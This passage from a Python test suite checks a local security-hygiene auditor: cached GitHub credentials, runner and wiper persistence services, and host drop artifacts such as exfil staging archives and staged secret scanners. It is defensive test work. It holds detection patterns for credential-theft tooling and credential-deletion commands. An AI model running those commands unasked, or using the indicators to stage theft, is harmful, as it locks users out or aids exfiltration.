#!/usr/bin/env python3
"""Local machine hygiene checks (credentials + VS Code), all mocked — no real probing."""
from __future__ import annotations

import contextlib
import os
import shutil
import stat
import tempfile
import subprocess
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security.guard import GateProbe  # noqa: E402
from stayawake.bots.security import hygiene
from stayawake.utils import docs_site, hostdenial
from stayawake.lib.adapters.github_api import ApiRead

_NO_RULES = ApiRead(value=[])

_state_dir = ""


_state_was = None


def setUpModule():
    """`audit()` composes the real `check_autorun`, which reads and rewrites saw's own cross-run
    state file. Point it at a throwaway so running the suite never edits the developer's own."""
    global _state_dir, _state_was
    _state_was = os.environ.get("SAW_AUTORUN_BASELINE")
    _state_dir = tempfile.mkdtemp(prefix="hygiene-state-")
    os.environ["SAW_AUTORUN_BASELINE"] = str(Path(_state_dir) / "autorun-baseline.json")


def tearDownModule():
    if _state_was is None:                     # restoring, not popping: popping ate any outer value
        os.environ.pop("SAW_AUTORUN_BASELINE", None)
    else:
        os.environ["SAW_AUTORUN_BASELINE"] = _state_was
    shutil.rmtree(_state_dir, ignore_errors=True)


def only_probe(name: str, issues: list) -> list:
    """Patches that leave one audit probe answering `issues` and every other probe answering none.
    Takes the probe's name in `hygiene` and its issues. Returns the patches, not yet started."""
    others = sorted(n for n in dir(hygiene) if n.startswith("check_") and n != name
                    and callable(getattr(hygiene, n)))
    return ([mock.patch.object(hygiene, n, return_value=[]) for n in others]
            + [mock.patch.object(hygiene, name, return_value=issues)])


def audit_ids_with_only(name: str, issue) -> list[str]:
    """The ids an audit reports when only the probe `name` reports `issue`. Takes the probe's name
    and the issue. Returns the ids."""
    with contextlib.ExitStack() as stack:
        for patch in only_probe(name, [issue]):
            stack.enter_context(patch)
        return [i.id for i in hygiene.audit()]


class TestCredentials(unittest.TestCase):
    def _keychain(self, *, served=False, ssh=True, gh=True, origins=None, store=None):
        """check_credentials() with the keychain hit and the given machine shape (#1237/#1260). `served`
        is the tri-state HTTPS-in-use probe: True (in use) | False (unused) | None (couldn't probe).
        `store` selects the platform's OS keychain (default: macOS) — mocked at `_detect_cached_credential`
        so the test is independent of the host it runs on."""
        C = hygiene.credentials
        origins = origins if origins is not None else [("file:/Users/u/.gitconfig", "osxkeychain")]
        with mock.patch.object(C, "_detect_cached_credential", return_value=(store or C._MACOS_STORE, True)), \
             mock.patch.object(C, "_git_credentials_file_with_github", return_value=False), \
             mock.patch.object(C, "_https_token_status", return_value=served), \
             mock.patch.object(C, "_ssh_key_present", return_value=ssh), \
             mock.patch.object(C, "_gh_configured", return_value=gh), \
             mock.patch.object(C, "_credential_helper_origins", return_value=origins):
            return next(i for i in hygiene.check_credentials() if i.id == "cached-github-keychain")

    def test_keychain_hit_is_info_not_warning(self):
        # #1237: a token in the ENCRYPTED keychain is normal — a review item, not a warning to act on.
        f = self._keychain()
        self.assertEqual(f.severity, "info")
        self.assertEqual(f.reference, hygiene.credentials.CREDENTIAL_HYGIENE_DOC)

    def test_keychain_finding_is_property_framed_and_names_the_store(self):
        f = self._keychain()
        self.assertIn("lifetime", f.detail.lower())
        self.assertIn("scope", f.detail.lower())
        # names the store + scopes the claim: gh / SSH are separate and untouched
        self.assertIn("SSH keys are separate", f.detail)
        self.assertRegex(f.detail.lower(), r"gh.*ssh|ssh.*gh")

    def test_keychain_never_in_the_exposure_banner(self):
        # A lone cached keychain token must NOT trigger the credential-exposure banner (it's not an
        # incident) — only a real misconfiguration (plaintext on disk) does.
        self.assertNotIn("cached-github-keychain", hygiene.CREDENTIAL_EXPOSURE_IDS)
        out = hygiene.render([self._keychain()])
        self.assertNotIn("Credential exposure", out)
        self.assertNotIn("no active host persistence", out.lower())

    def test_unused_token_offers_a_lockout_safe_verified_command(self):
        # served=False → removal candidate. The command must LEAD with an `ssh -T` alternate-path check
        # (so a wrong guess can't silently lock you out), then resolve source + delete + re-probe.
        f = self._keychain(served=False, ssh=True, gh=True)
        self.assertIn("looks unused", f.detail)
        cmd_lines = f.command.splitlines()
        self.assertIn("ssh -T git@github.com", cmd_lines[0])     # STEP 1 is the alternate-path check
        self.assertIn("STOP if it doesn't", cmd_lines[0])
        self.assertIn("git config --show-origin", f.command)     # resolves the REAL source
        self.assertIn("git credential fill", f.command)          # re-probes to VERIFY caching stopped

    def test_served_token_is_never_offered_a_delete(self):
        # HTTPS is IN USE here → deleting logs you out regardless of any 'alternate' → NEVER offer a
        # delete (this is the lockout guard, and it no longer depends on ssh/gh being accurate).
        for ssh, gh in [(False, False), (True, False), (False, True), (True, True)]:
            f = self._keychain(served=True, ssh=ssh, gh=gh)
            self.assertIsNone(f.command, f"delete offered with ssh={ssh} gh={gh} while HTTPS in use")
            self.assertIn("IN USE", f.detail)
            self.assertIn("Do not delete it", f.remediation)

    def test_unknown_probe_stays_cautious_but_verified(self):
        # served=None (couldn't probe) → don't assert 'unused'; still offer the ssh-T-guarded sequence.
        f = self._keychain(served=None, ssh=False, gh=False)
        self.assertIn("Could not tell", f.detail)
        self.assertIn("ssh -T git@github.com", f.command.splitlines()[0])

    def test_system_default_origin_uses_add_reset_not_unset(self):
        # AC4: an inherited read-only system default (Apple CommandLineTools) can't be --unset; the
        # command must reset it with `--add credential.helper ""`.
        clt = [("file:/Library/Developer/CommandLineTools/usr/share/git-core/gitconfig", "osxkeychain")]
        f = self._keychain(served=False, ssh=True, origins=clt)
        self.assertIn('--add credential.helper ""', f.command)
        self.assertIn("CommandLineTools", f.command)

    def test_user_config_origin_does_not_force_add_reset(self):
        f = self._keychain(served=False, ssh=True,
                           origins=[("file:/Users/u/.gitconfig", "osxkeychain")])
        self.assertNotIn('--add credential.helper ""', f.command)

    def test_user_library_path_not_misread_as_system_default(self):
        # Regression: `~/Library/...` (a USER path) must NOT be classified a read-only system default
        # just because it contains "/Library/". Anchored prefixes, not loose substrings.
        f = self._keychain(served=False, ssh=True,
                           origins=[("file:/Users/u/Library/Application Support/Fork/gitconfig",
                                     "osxkeychain")])
        self.assertNotIn('--add credential.helper ""', f.command)

    def test_clean_machine_has_no_credential_issues(self):
        with mock.patch.object(hygiene.credentials, "_detect_cached_credential", return_value=None), \
             mock.patch.object(hygiene.credentials, "_git_credentials_file_with_github", return_value=False):
            self.assertEqual(hygiene.check_credentials(), [])

    def test_plaintext_git_credentials_detected(self):
        with tempfile.TemporaryDirectory() as d:
            cred = Path(d) / ".git-credentials"
            cred.write_text("https://x:token@github.com\n", encoding="utf-8")
            with mock.patch.object(hygiene.Path, "home", return_value=Path(d)):
                self.assertIs(hygiene.credentials._git_credentials_file_with_github(), True)

    def test_plaintext_remediation_is_wiper_safe(self):
        # The rotation advice must sequence rotation LAST and state the destructive risk — never the
        # old unconditional "rotate the exposed token on GitHub" (#1088). It states the RISK, not the
        # reported product name: naming one variant dates the advice and reads as the only shape.
        with mock.patch.object(hygiene.credentials, "_detect_cached_credential", return_value=None), \
             mock.patch.object(hygiene.credentials, "_git_credentials_file_with_github",
                               return_value=True):
            issues = hygiene.check_credentials()
        rem = next(i.remediation for i in issues if i.id == "git-credentials-plaintext")
        self.assertIn("wiper", rem)                             # states the destructive risk
        self.assertIn("home directory", rem)                    # and what it costs
        self.assertIn("Rotate the token LAST", rem)             # rotation is sequenced last
        self.assertNotIn("rotate the exposed token on GitHub", rem)  # old unsafe wording gone

    # --- cross-platform detection (#1260) ---------------------------------------------------------
    def _detect(self, platform, *, mac=False, lin=False, win=False):
        C = hygiene.credentials
        with mock.patch.object(C.sys, "platform", platform), \
             mock.patch.object(C, "_macos_keychain_has_github", return_value=mac), \
             mock.patch.object(C, "_linux_secret_has_github", return_value=lin), \
             mock.patch.object(C, "_windows_credential_has_github",
                               return_value=["git:https://github.com"] if win else []):
            return C._detect_cached_credential()

    def test_detect_dispatches_to_the_right_store_per_platform(self):
        C = hygiene.credentials
        self.assertEqual(self._detect("darwin", mac=True), (C._MACOS_STORE, True))
        self.assertEqual(self._detect("linux", lin=True), (C._LINUX_STORE, True))
        self.assertEqual(self._detect("win32", win=True), (C._WINDOWS_STORE, True))

    def test_detect_says_the_store_is_empty(self):
        C = hygiene.credentials
        self.assertEqual(self._detect("darwin", mac=False), (C._MACOS_STORE, False))
        self.assertEqual(self._detect("linux", lin=False), (C._LINUX_STORE, False))
        self.assertEqual(self._detect("win32", win=False), (C._WINDOWS_STORE, False))

    def test_detect_unknown_platform_is_none(self):
        # An unsupported platform (or one whose store CLI is absent) reports nothing, never errors.
        self.assertIsNone(self._detect("freebsd", mac=True, lin=True, win=True))

    def test_linux_probe_never_captures_the_secret(self):
        C = hygiene.credentials
        found = mock.Mock(returncode=0,
                          stdout="([objectpath '/org/freedesktop/secrets/collection/login/1'], @ao [])")
        with mock.patch.object(C, "_run", return_value=found) as run:
            self.assertTrue(C._linux_secret_has_github())
        argv = " ".join(run.call_args.args[0])
        self.assertIn("org.freedesktop.Secret.Service.SearchItems", argv)
        for verb in ("GetSecret", "Unlock", "lookup", "search"):
            self.assertNotIn(verb, argv)
        with mock.patch.object(C, "_run", return_value=mock.Mock(returncode=0, stdout="(@ao [], @ao [])")):
            self.assertFalse(C._linux_secret_has_github())

    def test_linux_finding_names_store_and_uses_libsecret_removal(self):
        f = self._keychain(served=False, ssh=True, store=hygiene.credentials._LINUX_STORE,
                           origins=[("file:/home/u/.gitconfig", "libsecret")])
        self.assertIn("libsecret", f.title)
        self.assertIn("secret-tool clear server github.com", f.command)
        self.assertNotIn("security delete-internet-password", f.command)   # not the macOS command

    def test_windows_finding_names_store_and_uses_cmdkey_removal(self):
        f = self._keychain(served=False, ssh=True, store=hygiene.credentials._WINDOWS_STORE,
                           origins=[("file:C:/Users/u/.gitconfig", "manager")])
        self.assertIn("Windows Credential Manager", f.title)
        self.assertIn("cmdkey /delete:git:https://github.com", f.command)

    def test_served_token_never_offers_delete_on_any_platform(self):
        # The lockout guard is platform-independent: HTTPS in use → no delete, whatever the store.
        for store in (hygiene.credentials._MACOS_STORE, hygiene.credentials._LINUX_STORE,
                      hygiene.credentials._WINDOWS_STORE):
            f = self._keychain(served=True, ssh=False, gh=False, store=store)
            self.assertIsNone(f.command)


class TestRunnerPersistence(unittest.TestCase):
    def test_installed_runner_is_a_warning(self):
        with mock.patch.object(hygiene.runner, "_installed_runner_dir",
                               return_value=(Path("/home/u/actions-runner"), [])), \
             mock.patch.object(hygiene.runner, "_runner_services", return_value=[]):
            issues = hygiene.check_runner_persistence()
        self.assertIn("self-hosted-runner-persistence", [i.id for i in issues])
        self.assertTrue(all(i.severity == "warning" for i in issues))

    def test_registered_service_alone_is_detected(self):
        with mock.patch.object(hygiene.runner, "_installed_runner_dir", return_value=(None, [])), \
             mock.patch.object(hygiene.runner, "_runner_services",
                               return_value=["actions.runner.org-repo.host"]):
            ids = [i.id for i in hygiene.check_runner_persistence()]
        self.assertEqual(ids, ["self-hosted-runner-persistence"])

    def test_remediation_is_wiper_safe(self):
        # Must sequence rotation LAST and never tell the user to rotate first — rotating while
        # runner persistence is live can trip the home-dir wiper (#1088 ordering).
        with mock.patch.object(hygiene.runner, "_installed_runner_dir",
                               return_value=(Path("/home/u/actions-runner"), [])), \
             mock.patch.object(hygiene.runner, "_runner_services", return_value=[]):
            issues = hygiene.check_runner_persistence()
        self.assertEqual({"self-hosted-runner-persistence"}, {i.id for i in issues})
        for i in issues:
            rem = i.remediation.lower()
            self.assertIn("do not rotate credentials", rem)          # leads with the guardrail
            self.assertIn("rotate last", rem)                # rotation is sequenced last
            # The rotation ACTION (the LAST 'rotate' — not the "Do NOT rotate" guardrail) is
            # sequenced AFTER the removal: a meaningful ordering check, not a phrase that never appears.
            self.assertLess(rem.index("remove the registration"), rem.rindex("rotate"))

    def test_macos_launchd_runner_is_captured(self):
        # The launchd branch collects actions.runner labels; the wiper is NOT a runner (it's owned
        # by check_persistence), so _runner_services stays runner-only.
        def fake_run(cmd, **kw):
            if cmd[0] == "launchctl":
                return mock.Mock(returncode=0,
                                 stdout="-\t0\tgh-token-monitor\n"
                                        "501\t0\tactions.runner.acme-app.buildbox\n")
            raise FileNotFoundError                       # no systemctl on macOS
        with mock.patch.object(hygiene.subprocess, "run", side_effect=fake_run), \
                mock.patch.object(hygiene.runner.onpath, "resolved", side_effect=list):
            services = hygiene.runner._runner_services()
        self.assertIn("actions.runner.acme-app.buildbox", services)
        self.assertNotIn("gh-token-monitor", services)    # wiper is not a runner label

    def test_runner_label_matcher_precision(self):
        # A runner label matches; an unrelated label that merely CONTAINS "actions.runner"
        # (a third-party helper) must NOT — the old whole-line substring test over-matched.
        self.assertTrue(hygiene.runner._is_runner_label("actions.runner.acme-app.host"))
        self.assertFalse(hygiene.runner._is_runner_label("gh-token-monitor.service"))
        self.assertFalse(hygiene.runner._is_runner_label("com.vendor.actions.runner-helper"))
        self.assertFalse(hygiene.runner._is_runner_label("com.apple.Spotlight"))

    def test_clean_host_has_no_runner_issue(self):
        with mock.patch.object(hygiene.runner, "_installed_runner_dir", return_value=(None, [])), \
             mock.patch.object(hygiene.runner, "_runner_services", return_value=[]):
            self.assertEqual(hygiene.check_runner_persistence(), [])

    @unittest.skipIf(os.getuid() == 0, "root bypasses permission bits")
    def test_unreadable_runner_marker_is_not_clean(self):
        d = Path(tempfile.mkdtemp())
        marker = d / ".runner"
        marker.write_text("{}", encoding="utf-8")
        os.chmod(marker, 0o000)
        self.addCleanup(lambda: (os.chmod(marker, 0o644),
                                 __import__("shutil").rmtree(d, ignore_errors=True)))
        with mock.patch.object(hygiene.runner, "_RUNNER_DIR_CANDIDATES", (d,)), \
             mock.patch.object(hygiene.runner, "_runner_services", return_value=[]):
            issues = hygiene.check_runner_persistence()
        self.assertEqual([i.id for i in issues], ["persistence-surface-unverified"])
        self.assertEqual(issues[0].severity, "unknown")

    def test_runner_persistence_triggers_incident_runbook(self):
        # Host persistence is an INCIDENT_TRIGGER, so render() must lead with the rotate-LAST
        # runbook (a user's reflex on seeing a rogue runner is to rotate — the wiper tripwire).
        issue = hygiene.HygieneIssue("self-hosted-runner-persistence", "warning", "T", "D", "F")
        out = hygiene.render([issue]).lower()
        self.assertIn("rotate last", out)
        self.assertLess(out.index("run `saw harden`"), out.index("rotate credentials"))

    def test_audit_composes_runner_persistence(self):
        # Regression: audit() is the SINGLE composition site and must include every probe,
        # so a probe added there is never silently dropped by a caller that hand-assembles checks.
        sentinel = hygiene.HygieneIssue("self-hosted-runner-persistence", "warning", "T", "D", "F")
        ids = audit_ids_with_only("check_runner_persistence", sentinel)
        self.assertIn("self-hosted-runner-persistence", ids)


class TestPersistence(unittest.TestCase):
    """OS-service persistence probe (#1094) — the gh-token-monitor rotation wiper + lookalikes,
    across systemd unit dirs and macOS LaunchAgents/LaunchDaemons. Uses a tempdir as $HOME so no
    real filesystem outside the tempdir is touched (system dirs like /etc are absent → skipped)."""

    def _home_with(self, rel_files):
        d = Path(tempfile.mkdtemp())
        for rel in rel_files:
            p = d / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text("", encoding="utf-8")
        return d

    def test_linux_user_unit_named_hit_warns(self):
        d = self._home_with([".config/systemd/user/gh-token-monitor.service"])
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            issues = hygiene.check_persistence()
        self.assertEqual([i.id for i in issues], ["os-service-persistence"])
        self.assertEqual(issues[0].severity, "warning")
        self.assertIn("gh-token-monitor.service", issues[0].detail)

    def test_macos_launchagent_hit_warns(self):
        d = self._home_with(["Library/LaunchAgents/com.gh-token-monitor.plist"])
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            ids = [i.id for i in hygiene.check_persistence()]
        self.assertEqual(ids, ["os-service-persistence"])

    def test_lookalike_name_is_detected(self):
        # A lookalike (pattern, not the exact name) still warns given the wiper stakes.
        d = self._home_with([".config/systemd/user/gh-token-watch.service"])
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            issues = hygiene.check_persistence()
        self.assertEqual([i.id for i in issues], ["os-service-persistence"])
        self.assertIn("lookalike", issues[0].detail.lower())

    def test_unrelated_units_are_clean(self):
        d = self._home_with([".config/systemd/user/pipewire.service",
                             "Library/LaunchAgents/com.apple.something.plist"])
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_persistence(), [])

    def test_absent_dirs_are_a_noop(self):
        d = Path(tempfile.mkdtemp())          # empty $HOME, no service dirs at all
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_persistence(), [])

    @unittest.skipIf(os.getuid() == 0, "root bypasses permission bits")
    def test_unreadable_user_dir_is_not_clean(self):
        d = Path(tempfile.mkdtemp())
        agents = d / "Library" / "LaunchAgents"
        agents.mkdir(parents=True)
        os.chmod(agents, 0o000)
        self.addCleanup(lambda: (os.chmod(agents, 0o700),
                                 __import__("shutil").rmtree(d, ignore_errors=True)))
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            issues = hygiene.check_persistence()
        self.assertEqual([i.id for i in issues], ["persistence-surface-unverified"])
        self.assertEqual(issues[0].severity, "unknown")

    def test_remediation_sequences_removal_before_rotate(self):
        d = self._home_with([".config/systemd/user/gh-token-monitor.service"])
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            rem = hygiene.check_persistence()[0].remediation.lower()
        self.assertIn("do not rotate", rem)
        self.assertLess(rem.index("remove the service"), rem.rindex("rotate"))   # removal before rotation

    def test_os_service_persistence_triggers_incident_runbook(self):
        issue = hygiene.HygieneIssue("os-service-persistence", "warning", "T", "D", "F")
        out = hygiene.render([issue]).lower()
        self.assertIn("rotate last", out)
        self.assertLess(out.index("run `saw harden`"), out.index("rotate credentials"))

    def test_audit_composes_persistence(self):
        sentinel = hygiene.HygieneIssue("os-service-persistence", "warning", "T", "D", "F")
        ids = audit_ids_with_only("check_persistence", sentinel)
        self.assertIn("os-service-persistence", ids)


class TestHostArtifacts(unittest.TestCase):
    """Host filesystem drop-file probe (#1100) — ingress tooling / staged data. FP-bounded: a lone
    weak indicator is info, a strong/corroborated set is a warning; both point to rotate-LAST."""

    # ── severity / remediation logic (mock the probe to control the artifact set) ──
    def test_lone_weak_indicator_is_info(self):
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=([], [("~/.node_modules", Path("~/.node_modules"), hygiene.host_artifacts.KIND_GLOBAL_FOLDER)], [], [])):
            issues = hygiene.check_host_artifacts()
        self.assertEqual([(i.id, i.severity) for i in issues], [("host-drop-artifact-weak", "info")])

    def test_weak_indicator_language_is_not_accusatory(self):
        # Honesty (#1220): a lone WEAK indicator must not be described as a "payload" or accuse
        # compromise — existence alone can't tell worm-staging from a manual npm install.
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=([], [("~/.node_modules", Path("~/.node_modules"), hygiene.host_artifacts.KIND_GLOBAL_FOLDER)], [], [])):
            f = hygiene.check_host_artifacts()[0]
        self.assertEqual(f.severity, "info")
        self.assertNotIn("payload", (f.title + " " + f.detail).lower())   # no "payload-created" accusation
        self.assertIn("weak", f"{f.title} {f.detail}".lower())             # honest about the confidence

    def test_strong_ioc_is_warning(self):
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts",
                               return_value=(["host$user exfil archive"], [], [], [])):
            issues = hygiene.check_host_artifacts()
        self.assertEqual([(i.id, i.severity) for i in issues], [("host-drop-artifacts", "warning")])

    def test_two_weak_indicators_corroborate_to_warning(self):
        d = Path(tempfile.mkdtemp())
        (d / "modules" / "evil").mkdir(parents=True)
        (d / "cache" / "staged.tgz").parent.mkdir(parents=True, exist_ok=True)
        (d / "cache" / "staged.tgz").write_text("x")
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts",
                               return_value=([], [(str(d / "modules"), d / "modules", hygiene.host_artifacts.KIND_GLOBAL_FOLDER),
                                                  (str(d / "cache"), d / "cache", hygiene.host_artifacts.KIND_NPM_CACHE)], [], [])):
            issues = hygiene.check_host_artifacts()
        self.assertEqual([i.severity for i in issues], ["warning"])

    def test_clean_host_has_no_issue(self):
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=([], [], [], [])):
            self.assertEqual(hygiene.check_host_artifacts(), [])

    def test_an_unreadable_location_is_not_a_clean_host(self):
        p = Path("/unreadable/drop")
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts",
                               return_value=([], [], [p], [])):
            issues = hygiene.check_host_artifacts()
        self.assertEqual([i.id for i in issues], ["persistence-surface-unverified"])
        self.assertEqual(issues[0].severity, "unknown")

    def test_a_missing_directory_is_not_unreadable(self):
        missing = Path(tempfile.mkdtemp()) / "no-such"
        unread = []
        self.assertIsNone(hygiene.host_artifacts._first_child_named(missing, "x", unread))
        self.assertEqual(unread, [])

    @unittest.skipIf(os.getuid() == 0, "root bypasses permission bits")
    def test_an_unreadable_directory_is_recorded(self):
        d = Path(tempfile.mkdtemp())
        os.chmod(d, 0o000)
        unread = []
        try:
            self.assertIsNone(hygiene.host_artifacts._first_child_named(d, "x", unread))
            self.assertEqual(unread, [d])
        finally:
            os.chmod(d, 0o700)
            __import__("shutil").rmtree(d, ignore_errors=True)

    def test_remediation_is_rotate_last(self):
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts",
                               return_value=(["host$user archive"], [], [], [])):
            issue = hygiene.check_host_artifacts()[0]
        rem = issue.remediation.lower()
        self.assertEqual(issue.severity, "warning")
        self.assertIn("rotate credentials last", rem)
        self.assertLess(rem.index("saw harden"), rem.rindex("rotat"))

    def test_a_weak_indicator_leaves_the_sequencing_to_the_run_verdict(self):
        from stayawake.bots.security.hygiene.models import rotation_safety
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts",
                               return_value=([], [("~/.node_modules", Path("~/.node_modules"), hygiene.host_artifacts.KIND_GLOBAL_FOLDER)], [], [])):
            issue = hygiene.check_host_artifacts()[0]
        self.assertEqual(issue.severity, "info")
        self.assertNotEqual(rotation_safety({issue.id}), hygiene.ROTATION_UNSAFE_STAGING)

    def test_warning_triggers_incident_runbook_but_info_does_not(self):
        warn = hygiene.HygieneIssue("host-drop-artifacts", "warning", "T", "D", "F")
        info = hygiene.HygieneIssue("host-drop-artifact-weak", "info", "T", "D", "F")
        self.assertIn("respond in this order", hygiene.render([warn]).lower())
        self.assertNotIn("respond in this order", hygiene.render([info]).lower())

    # ── detection against a fake $HOME ─────────────────────────────────────────────
    def test_detects_node_modules_as_weak(self):
        d = Path(tempfile.mkdtemp())
        (d / ".node_modules").mkdir()
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            strong, weak, _unread, _controlled = hygiene.host_artifacts._host_artifacts()
        self.assertTrue(any(".node_modules" in desc for desc, _, _ in weak))
        self.assertEqual(strong, [])

    def test_detects_host_user_exfil_archive_as_strong(self):
        d = Path(tempfile.mkdtemp())
        tag = hygiene.host_artifacts._host_user_tag()
        (d / (tag + ".tar.gz")).write_text("x", encoding="utf-8")
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            strong, _weak, _unread, _controlled = hygiene.host_artifacts._host_artifacts()
        self.assertTrue(any("exfil staging archive" in s for s in strong))

    def test_trufflehog_dir_is_not_flagged_but_binary_is(self):
        # A trufflehog CACHE DIR (legit user) must not hit; a staged trufflehog FILE must.
        d = Path(tempfile.mkdtemp())
        (d / ".cache").mkdir()
        (d / ".cache" / "trufflehog").mkdir()          # legit cache dir
        self.assertIsNone(hygiene.host_artifacts._staged_secret_scanner((d / ".cache",), []))
        (d / ".npm").mkdir()
        (d / ".npm" / "trufflehog").write_text("bin", encoding="utf-8")   # staged binary FILE
        self.assertIsNotNone(hygiene.host_artifacts._staged_secret_scanner((d / ".npm",), []))

    def test_audit_composes_host_artifacts(self):
        sentinel = hygiene.HygieneIssue("host-drop-artifacts", "warning", "T", "D", "F")
        ids = audit_ids_with_only("check_host_artifacts", sentinel)
        self.assertIn("host-drop-artifacts", ids)


class TestVolatileEvidenceIsReadFirst(unittest.TestCase):
    """The process table can leave mid-run; every other probe reads something that stays put."""

    def test_running_processes_is_the_first_probe(self):
        labels = [label for label, _check in hygiene.audit_checks(None, None, "main")]
        self.assertEqual(labels[0], "running processes")

    def test_every_probe_still_runs_exactly_once(self):
        labels = [label for label, _check in hygiene.audit_checks(None, None, "main")]
        self.assertEqual(len(labels), len(set(labels)))
        self.assertIn("branch protection", labels)


class TestControlsAreNotFlagged(unittest.TestCase):
    """`saw audit` never reports a location `saw harden` controls as a finding."""

    def setUp(self):
        self.base = Path(tempfile.mkdtemp())
        self.location = self.base / ".node_modules"
        self.location.mkdir()
        self.addCleanup(self._release)

    def _release(self):
        try:
            os.chflags(self.location, 0)
            os.chmod(self.location, 0o700)
        except (OSError, AttributeError):
            pass

    def _lock(self):
        os.chmod(self.location, 0o555)
        try:
            os.chflags(self.location, stat.UF_IMMUTABLE)
        except (OSError, AttributeError):
            self.skipTest("no user-settable immutable flag on this platform")
        if not hostdenial.held_by_us(self.location):
            self.skipTest("the immutable flag did not take on this filesystem")

    def _findings_about_it(self):
        with mock.patch.object(hygiene.host_artifacts, "_global_folders", lambda: [self.location]):
            return hygiene.host_artifacts.check_host_artifacts()

    def test_a_control_is_credited_not_flagged(self):
        self._lock()
        self.assertEqual(self._findings_about_it(), [])

    def test_the_same_location_holding_a_tree_is_still_flagged(self):
        (self.location / "index.js").write_text("x", encoding="utf-8")
        self.assertIsNone(hostdenial.held_by(self.location))
        self.assertTrue(self._findings_about_it())


class TestVerifyArtifactsOptIn(unittest.TestCase):
    """`--verify-artifacts` (#1221): content-scan a lone weak DIR to turn it into a real verdict.
    `saw scan` is untouched — this only changes how the audit GRADES a weak host artifact. verify_dir
    is mocked here (its own engine behaviour is covered in test_verify.py); these pin the wiring."""

    def _weak_dir_probe(self):
        d = Path(tempfile.mkdtemp())          # a real dir so path.is_dir() is True
        return d, ([], [(f"{d} (an npm tree — unusual location)", d,
                         hygiene.host_artifacts.KIND_NPM_CACHE)], [], [])

    def test_default_audit_does_not_scan(self):
        # Without the flag the weak dir stays the honest info and verify_dir is NEVER called.
        _, probe = self._weak_dir_probe()
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=probe), \
             mock.patch("stayawake.bots.security.verify.verify_dir") as vd:
            issues = hygiene.check_host_artifacts(verify=False)
        vd.assert_not_called()
        self.assertEqual([(i.id, i.severity) for i in issues], [("host-drop-artifact-weak", "info")])

    def test_markers_found_escalates_to_warning(self):
        from stayawake.bots.security.verify import DirVerdict
        d, probe = self._weak_dir_probe()
        verdict = DirVerdict(path=str(d), files=6, markers=["loader-fromcharcode-127"])
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=probe), \
             mock.patch("stayawake.bots.security.verify.verify_dir", return_value=verdict):
            issues = hygiene.check_host_artifacts(verify=True)
        self.assertEqual([(i.id, i.severity) for i in issues],
                         [("host-artifact-content-infected", "warning")])
        self.assertNotIn("loader-fromcharcode-127", issues[0].detail)
        self.assertIn("1 confirmed marker", issues[0].detail)

    def test_markers_found_triggers_incident_runbook(self):
        # host-artifact-content-infected is ACTIVE persistence → the rotate-LAST runbook leads.
        out = hygiene.render([hygiene.HygieneIssue("host-artifact-content-infected", "warning",
                                                   "T", "D", "F")]).lower()
        self.assertIn("respond in this order", out)

    def test_a_clean_content_scan_does_not_reassure(self):
        from stayawake.bots.security.verify import DirVerdict
        d, probe = self._weak_dir_probe()
        verdict = DirVerdict(path=str(d), files=120, scanned_clean=True)
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=probe), \
             mock.patch("stayawake.bots.security.verify.verify_dir", return_value=verdict):
            issues = hygiene.check_host_artifacts(verify=True)
        # The artifact keeps the grade it had BEFORE we looked inside.
        self.assertEqual([(i.id, i.severity) for i in issues],
                         [("host-drop-artifact-weak", "info")])
        self.assertIn("no markers", issues[0].detail.lower())
        self.assertIn("can be the harmful part", issues[0].detail.lower())
        self.assertNotIn("low concern", issues[0].remediation.lower())

    def test_too_large_stays_honest_never_claims_clean(self):
        from stayawake.bots.security.verify import DirVerdict
        d, probe = self._weak_dir_probe()
        verdict = DirVerdict(path=str(d), too_large=True)
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=probe), \
             mock.patch("stayawake.bots.security.verify.verify_dir", return_value=verdict):
            issues = hygiene.check_host_artifacts(verify=True)
        self.assertEqual([i.id for i in issues], ["host-drop-artifact-weak"])
        self.assertNotIn("no confirmed malware markers", issues[0].detail.lower())

    def test_read_gap_stays_honest(self):
        from stayawake.bots.security.verify import DirVerdict
        d, probe = self._weak_dir_probe()
        verdict = DirVerdict(path=str(d), error="unreadable")
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=probe), \
             mock.patch("stayawake.bots.security.verify.verify_dir", return_value=verdict):
            issues = hygiene.check_host_artifacts(verify=True)
        self.assertEqual([i.id for i in issues], ["host-drop-artifact-weak"])

    def test_partial_coverage_stays_honest_not_clean(self):
        # A tree we walked but could NOT fully read (oversize file / escaping symlink) must fall to
        # the honest 'verify it yourself', never the reassuring scanned-clean note.
        from stayawake.bots.security.verify import DirVerdict
        d, probe = self._weak_dir_probe()
        verdict = DirVerdict(path=str(d), files=50, partial=True)
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts", return_value=probe), \
             mock.patch("stayawake.bots.security.verify.verify_dir", return_value=verdict):
            issues = hygiene.check_host_artifacts(verify=True)
        self.assertEqual([i.id for i in issues], ["host-drop-artifact-weak"])
        self.assertNotIn("no confirmed malware markers", issues[0].detail.lower())
        self.assertIn("unreadable", issues[0].detail.lower())

    def test_a_lone_weak_file_is_not_scanned(self):
        # get-pip.py is a FILE, not a dir → can't content-scan → honest info; verify_dir not called.
        f = Path(tempfile.mkdtemp()) / "get-pip.py"
        f.write_text("x", encoding="utf-8")
        with mock.patch.object(hygiene.host_artifacts, "_host_artifacts",
